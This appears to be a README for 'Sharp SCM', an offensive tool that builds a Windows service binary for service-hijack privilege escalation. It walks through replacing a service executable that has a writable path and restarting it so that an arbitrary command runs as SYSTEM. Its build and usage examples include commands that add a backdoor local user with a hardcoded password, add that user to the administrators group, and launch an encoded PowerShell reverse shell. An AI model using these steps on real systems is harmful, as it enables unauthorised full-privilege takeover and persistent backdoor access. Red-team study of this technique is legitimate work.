# Sharp SCM

A minimal C# Windows Service binary for service binary hijack privilege escalation.

When a Windows service has a writable binary path (weak ACLs, unquoted service path, etc.), you can replace the original executable with this payload. The service runs as `NT AUTHORITY\SYSTEM`, so any command you specify executes with full privileges.

## How It Works

The binary implements the Windows Service Control Manager (SCM) interface (`ServiceBase`), so it behaves like a legitimate service:

1. SCM calls `OnStart()` on service start
2. The payload runs in a background thread (so `OnStart` returns within the SCM timeout)
3. `cmd.exe /c <your command>` executes as SYSTEM

## Build

Requires [Mono](https://www.mono-project.com/) (`apt install mono-mcs`).

```bash
# Default payload (adds a local user)
make

# Custom service name and command
make SVC=wuauserv CMD='net localgroup administrators hacker /add'

# Reverse shell
make SVC=spooler CMD='powershell -e <base64>'
```

Parameters are printed during compilation so you always see what you're building.

## Usage

1. Find a service with a writable binary path
2. Build the payload with the matching service name:
   ```bash
   make SVC=<target_service> CMD='<your command>'
   ```
3. Replace the original binary with `dist/megapwnsvc.exe`
4. Restart the service:
   ```
   sc stop <target_service>
   sc start <target_service>
   ```
5. Your command runs as SYSTEM

## Parameters

| Parameter | Default | Description |
|-----------|---------|-------------|
| `SVC` | `edgeupdate` | Service name (must match the hijacked service) |
| `CMD` | `net users hacker 89dsfsji43A /add` | Command to execute as SYSTEM |

## Project Structure

```
sharp-scm/
├── Makefile
└── src/
    └── Program.cs
```
